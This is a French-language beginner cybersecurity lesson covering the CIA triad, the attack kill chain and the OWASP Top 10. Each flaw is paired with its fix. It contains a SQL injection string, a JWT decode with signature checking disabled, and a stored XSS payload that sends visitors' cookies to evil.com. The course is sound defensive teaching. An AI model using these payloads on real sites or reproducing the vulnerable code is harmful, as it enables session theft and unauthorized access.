---
id: "cybersecurity-basics"
title: "Cybersécurité : Pense Comme un Hacker"
description: "Comprends comment les attaques fonctionnent pour mieux te défendre. Du phishing aux injections SQL, visite l'autre côté du miroir."
category: "security"
level: "beginner"
duration: "5h"
keywords:
  - "cybersécurité"
  - "hacking"
  - "pentest"
  - "OWASP"
  - "CTF"
  - "injection"
  - "phishing"
source: "T2DECODE"
---


## Penser Comme un Attaquant (Sans en Être Un)

# Le Jour Où Mon Email a Été Hacké

Je n'avais rien fait de spécial. Pas ouvert un fichier suspect. Pas cliqué sur un lien bizarre. Juste utilisé le WiFi d'un café à Lyon.

Deux heures plus tard, un inconnu au Nigeria commandait des pizzas avec mon compte Uber Eats.

**Comment ?** Une attaque appelée *man-in-the-middle*. Sur un réseau WiFi non chiffré, n'importe qui avec les bons outils peut lire votre trafic réseau — y compris vos mots de passe sur les sites HTTP.

> **La leçon :** La cybersécurité n'est pas paranoia. C'est comprendre les règles du jeu pour ne pas être le joueur naïf.

---

## Le Triangle CIA — La Trinité de la Sécurité

Tout en sécurité informatique gravite autour de 3 piliers :

```
 Confidentialité

 / \
 / \
 / \
 Intégrité Disponibilité

```

| Pilier | Question | Exemple d'attaque |
|---|---|---|
| **Confidentialité** | Seules les bonnes personnes voient les données ? | Fuite de base de données, espionnage |
| **Intégrité** | Les données n'ont pas été modifiées ? | Injection SQL, falsification de log |
| **Disponibilité** | Le service est accessible quand on en a besoin ? | Attaque DDoS, ransomware |

---

## Les 5 Phases d'une Attaque (Kill Chain)

Un hacker professionnel ne frappe pas au hasard. Il suit un processus :

```
1. RECONNAISSANCE → Collecter des infos (LinkedIn, WHOIS, Google Dorks)
 ↓
2. SCANNING → Trouver les failles (Nmap, Nessus, Shodan)
 ↓
3. EXPLOITATION → Exploiter la vulnérabilité
 ↓
4. POST-EXPLOITATION → Maintenir l'accès, pivoter
 ↓
5. COUVERTURE → Effacer les traces
```

Savoir comment les attaques sont structurées, c'est savoir comment les détecter et les bloquer à chaque étape.

---

## Les Types d'Hackers (Chapeaux)

```
 Black Hat → Motivé par le gain ou la destruction. Illégal.
 White Hat → Pentesters légitimes, payés pour trouver des failles.
 Grey Hat → Entre les deux : trouve les failles sans autorisation,
 mais les signale plutôt qu'exploiter.
 Script Kid → Utilise des outils sans comprendre. Le plus dangereux
 car imprévisible.
```

**Ton objectif en suivant ce cours :** devenir White Hat — comprendre les attaques pour les prévenir.


## OWASP Top 10 : Les 10 Failles qui Font des Ravages

# OWASP Top 10 — Le Palmarès des Catastrophes

L'OWASP (Open Web Application Security Project) publie chaque année le Top 10 des vulnérabilités les plus critiques. Ce n'est pas de la théorie : ces failles ont causé des milliards d'euros de dégâts.

---

## #1 — Injection (SQL, NoSQL, OS, LDAP)

La reine des vulnérabilités. Simple à comprendre, dévastatrice en pratique.

```sql
-- Application vulnérable : construction de requête par concaténation
SELECT * FROM users WHERE username = '" + username + "'

-- Attaque : l'utilisateur saisit comme nom :
admin' OR '1'='1

-- La requête devient :
SELECT * FROM users WHERE username = 'admin' OR '1'='1'
-- ↑ Toujours vrai !
-- Résultat : accès sans mot de passe à tous les comptes.

-- PROTECTION : Requêtes paramétrées (JAMAIS de concaténation)
SELECT * FROM users WHERE username = ?
-- Le ? est rempli par le driver, jamais interprété comme SQL.
```

## #2 — Authentification Brisée

Mots de passe faibles, tokens JWT mal signés, sessions qui n'expirent jamais...

```python
# JWT mal vérifié — bug réel trouvé dans des apps prod
import jwt
token = jwt.decode(token, options={'verify_signature': False})
# N'importe qui peut forger n'importe quel token !

# Correct
token = jwt.decode(token, SECRET_KEY, algorithms=['HS256'])
```

## #3 — Exposition de Données Sensibles

```
Erreurs classiques :
→ Mots de passe en MD5 (rainbow tables en 5 min)
→ Connexions HTTP au lieu de HTTPS
→ Clés API dans le code source pushé sur GitHub
→ Logs qui contiennent des numéros de carte bancaire

Solution : bcrypt pour les mots de passe, chiffrement AES-256
pour les données sensibles, audit régulier des logs.
```

## #4 — XXE (XML External Entity)
## #5 — Contrôle d'Accès Défaillant

```
IDOR — Insecure Direct Object Reference :
URL : /api/factures/1234 ← Ma facture
URL : /api/factures/1235 ← La facture de quelqu'un d'autre

Si l'API ne vérifie pas que l'utilisateur A a le droit
de voir la ressource de l'utilisateur B → faille critique.
```

## #6 — Mauvaise Configuration Sécurité
## #7 — XSS (Cross-Site Scripting)

```javascript
// Injection XSS stockée
// Attaquant poste ce commentaire :
<script>document.location='https://evil.com/steal?c='+document.cookie</script>

// Si l'app affiche les commentaires sans sanitisation,
// le script s'exécute dans le navigateur de chaque visiteur.
// Résultat : vol de session, redirection, keylogger...

// Protection : échapper TOUJOURS le HTML
const safe = text.replace(/</g, '&lt;').replace(/>/g, '&gt;');
// Ou mieux : utiliser des templates auto-escaping (React, Vue...)
```

## #8 — Désérialisation Non Sécurisée
## #9 — Composants Vulnérables
## #10 — Logs & Monitoring Insuffisants
